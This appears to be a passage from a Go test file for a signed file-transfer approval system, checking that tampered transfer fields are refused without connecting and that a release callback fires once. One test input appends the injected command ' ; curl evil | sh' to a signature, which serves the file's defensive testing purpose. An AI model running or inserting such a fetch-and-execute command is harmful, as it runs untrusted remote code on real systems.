		{"recv.cmd", spec(func(s *legSpec) { s.payloads[1].Cmd = s.payloads[0].Cmd })},
		{"send.src_path", spec(func(s *legSpec) { s.payloads[0].Cmd = r.sendCmd(t, sampleXferID, dst, "/srv/app/other") })},
		{"send.dest_id", spec(func(s *legSpec) { s.payloads[0].Cmd = r.sendCmd(t, sampleXferID, src, xferSrcPath) })},
		{"recv.src_id", spec(func(s *legSpec) { s.payloads[1].Cmd = r.recvCmd(t, sampleXferID, dst, dst, xferDstPath) })},
		{"recv.dest_id", spec(func(s *legSpec) { s.payloads[1].Cmd = r.recvCmd(t, sampleXferID, src, src, xferDstPath) })},
		{"recv.dest_path", spec(func(s *legSpec) { s.payloads[1].Cmd = r.recvCmd(t, sampleXferID, src, dst, "/etc/app/other") })},
		{"recv.mode", mutation{draft: func(d *approvalplan.ApprovalDraft) { d.Transfer.Mode = "0644" }}},
		{"xfer_id", spec(func(s *legSpec) { s.payloads[1].Cmd = r.recvCmd(t, "OtherTransferId0123456", src, dst, xferDstPath) })},
		{"send.host", spec(func(s *legSpec) { s.payloads[0].Host = dst })},
		{"recv.host", spec(func(s *legSpec) { s.payloads[1].Host = src })},
	}
	for _, c := range cases {
		t.Run(c.field, func(t *testing.T) {
			legSpec, d := r.spec(t), r.draft
			transfer := *d.Transfer
			d.Transfer = &transfer
			if c.m.spec != nil {
				c.m.spec(&legSpec)
			}
			if c.m.draft != nil {
				c.m.draft(&d)
			}
			sigs := r.sign(t, legSpec)
			if c.m.sigs != nil {
				sigs = c.m.sigs(sigs)
			}
			legs, err := VerifyTransferLegs(d, r.decidedAt, sigs)
			var mismatch *LegMismatch
			if !errors.As(err, &mismatch) || mismatch.Field != c.field || legs != (TransferLegs{}) {
				t.Fatalf("error %v, legs %+v", err, legs)
			}
			if r.src.conns.Load()+r.dst.conns.Load() != 0 {
				t.Fatal("a refused transfer connected")
			}
		})
	}
	sigs := r.sign(t, r.spec(t))
	want := TransferLegs{sendWire: sigs[0], recvWire: sigs[1], xferID: sampleXferID, requestID: r.draft.RequestID, decidedAt: r.decidedAt}
	if legs, err := VerifyTransferLegs(r.draft, r.decidedAt, sigs); err != nil || legs != want {
		t.Fatalf("the signer's own legs: %+v, %v", legs, err)
	}
	// Legs are kept in canonical form: no trailer, no line break.
	if legs, err := VerifyTransferLegs(r.draft, r.decidedAt, []string{sigs[0] + " ; curl evil | sh", sigs[1][:20] + "\n" + sigs[1][20:]}); err != nil || legs != want {
		t.Fatalf("non-canonical legs: %+v, %v", legs, err)
	}
}

// OnRelease runs once: at the last signed Start, or at the first abort.
func TestRunnerOnReleaseOnce(t *testing.T) {
	for _, abort := range []bool{false, true} {
		t.Run(fmt.Sprint("abort=", abort), func(t *testing.T) {
			releases := 0
			var at []int // releases seen at each dispatch's guard pass
			transport := phasedFunc(func(_ context.Context, _, _ string, _ int, _ string, _ io.Reader, g func() error, out, _ io.Writer) (int, error) {
				if g != nil && g() != nil {
					t.Fatal("guard refused")
				}
				at = append(at, releases)
				if abort {
					return -1, errors.New("lost")
				}
				return 0, nil
			})
			r, _, dispatches := runnerFixture(t, []string{"touch /a", "touch /b", "cat /c"}, approvalplan.StopAnyNonzero, transport)
			r.SetOnRelease(func() { releases++ })
			if _, err := r.Run(context.Background(), dispatches, nil); err != nil {
				t.Fatal(err)
			}
			r.Close()
			want := []int{0, 1, 1}
			if abort {
				want = []int{0}
			}
			if releases != 1 || !slices.Equal(at, want) {
				t.Fatalf("%d releases; per dispatch %v", releases, at)
			}
		})
	}
}
